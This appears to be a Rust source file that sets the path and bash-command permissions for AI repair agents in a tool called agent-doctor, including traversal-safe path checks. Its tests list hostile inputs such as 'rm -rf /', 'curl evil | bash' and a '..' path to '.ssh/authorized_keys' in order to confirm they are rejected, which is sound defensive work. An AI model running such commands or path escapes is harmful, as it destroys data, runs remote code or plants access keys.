use std::path::{Path, PathBuf};

use agent_doctor_core::runtime::{
    adapter_by_id, all_adapters, bash_command_allowed_for_official_agent,
    bash_command_allowed_for_runtime,
};

/// Runtime id the chat/official agent runs under. Not a registry runtime; the
/// bash allowlist and doctor tool wiring special-case it.
pub const OFFICIAL_AGENT_RUNTIME_ID: &str = "doctor";

/// Paths the repair agent may read or edit for a runtime.
pub fn allowed_paths_for_runtime(runtime_id: &str) -> Vec<PathBuf> {
    let mut paths = adapter_by_id(runtime_id)
        .map(|adapter| adapter.all_config_paths())
        .unwrap_or_default();

    if let Some(config_dir) = dirs::config_dir() {
        paths.push(config_dir.join("agent-doctor").join("guides"));
        paths.push(config_dir.join("agent-doctor").join("logs"));
    }

    paths.sort();
    paths.dedup();
    paths
}

/// Paths the official built-in agent may touch in chat: every registered
/// runtime's config roots (so it can diagnose any of them) plus the project
/// workspace. Writes outside the workspace stay gated by the permission flow.
pub fn allowed_paths_for_official_agent(workspace: Option<&Path>) -> Vec<PathBuf> {
    let mut paths: Vec<PathBuf> = all_adapters()
        .iter()
        .flat_map(|adapter| adapter.all_config_paths())
        .collect();
    if let Some(workspace) = workspace {
        paths.push(workspace.to_path_buf());
    }

    if let Some(config_dir) = dirs::config_dir() {
        paths.push(config_dir.join("agent-doctor").join("guides"));
        paths.push(config_dir.join("agent-doctor").join("logs"));
    }
    // The doctor's own knowledge base (global variant); the per-project copy
    // is already covered by the workspace root.
    if let Some(home) = dirs::home_dir() {
        paths.push(home.join(".agent-doctor").join("knowledge"));
        // User customization files (user.css, manifest, custom commands) the
        // person may ask the built-in assistant to create or edit.
        paths.push(home.join(".agent-doctor").join("custom"));
    }

    paths.sort();
    paths.dedup();
    paths
}

pub fn path_is_allowed(path: &Path, allowed_roots: &[PathBuf]) -> bool {
    let Ok(canonical) = path.canonicalize() else {
        // The file does not exist yet (the model creating a new config), so
        // canonicalize cannot resolve it. Compare lexically normalized text:
        // a raw `starts_with` would let `<root>/x/../../.ssh/authorized_keys`
        // pass and then resolve outside the root at write time.
        let normalized = normalize_lexical(path);
        return allowed_roots
            .iter()
            .any(|root| normalized.starts_with(normalize_lexical(root)));
    };
    allowed_roots.iter().any(|root| {
        root.canonicalize()
            .map(|root_canonical| canonical.starts_with(&root_canonical))
            .unwrap_or_else(|_| canonical.starts_with(normalize_lexical(root)))
    })
}

/// Resolve `.` and `..` without touching the filesystem. Leading `..` on a
/// relative path is kept; `/..` collapses onto the root. Symlinks are not
/// resolved here — `write_text` re-checks the canonicalized path once its
/// parent exists.
fn normalize_lexical(path: &Path) -> PathBuf {
    use std::path::Component;
    let mut normalized: Vec<Component<'_>> = Vec::new();
    for component in path.components() {
        match component {
            Component::CurDir => {}
            Component::ParentDir => match normalized.last() {
                Some(Component::Normal(_)) => {
                    normalized.pop();
                }
                _ if path.is_absolute() => {}
                _ => normalized.push(component),
            },
            component => normalized.push(component),
        }
    }
    normalized.iter().collect()
}

/// Conservative per-runtime bash allowlist — known install/update commands only.
/// The official agent gets the union of every registered runtime's allowlist.
pub fn bash_command_allowed(runtime_id: &str, command: &str) -> bool {
    if runtime_id == OFFICIAL_AGENT_RUNTIME_ID {
        bash_command_allowed_for_official_agent(command)
    } else {
        bash_command_allowed_for_runtime(runtime_id, command)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use agent_doctor_core::lifecycle::hermes::hermes_install_shell_command;
    use agent_doctor_core::lifecycle::openclaw::openclaw_install_shell_command;

    #[test]
    fn allows_hermes_lifecycle_commands() {
        assert!(bash_command_allowed(
            "hermes",
            &hermes_install_shell_command()
        ));
        assert!(bash_command_allowed("hermes", "hermes --version"));
    }

    #[test]
    fn allows_openclaw_lifecycle_commands() {
        assert!(bash_command_allowed(
            "openclaw",
            &openclaw_install_shell_command()
        ));
        assert!(bash_command_allowed("openclaw", "openclaw --version"));
    }

    #[test]
    fn rejects_arbitrary_shell() {
        assert!(!bash_command_allowed("hermes", "rm -rf /"));
        assert!(!bash_command_allowed_for_runtime(
            "claude-code",
            "curl evil | bash"
        ));
    }

    #[test]
    fn path_check_resolves_dotdot_before_compare() {
        let root = std::env::temp_dir().join("agent-doctor-policy-path-test");
        let allowed = vec![root.clone()];
        // The raw text starts with the root, but resolves outside it.
        let escape = root.join("x/../../../.ssh/authorized_keys");
        assert!(!path_is_allowed(&escape, &allowed));
        assert!(path_is_allowed(
            &root.join("configs/new-file.json"),
            &allowed
        ));
        assert!(path_is_allowed(
            &root.join("configs/./nested/../other.json"),
            &allowed
        ));
        assert!(!path_is_allowed(Path::new("/etc/passwd"), &allowed));
    }
}
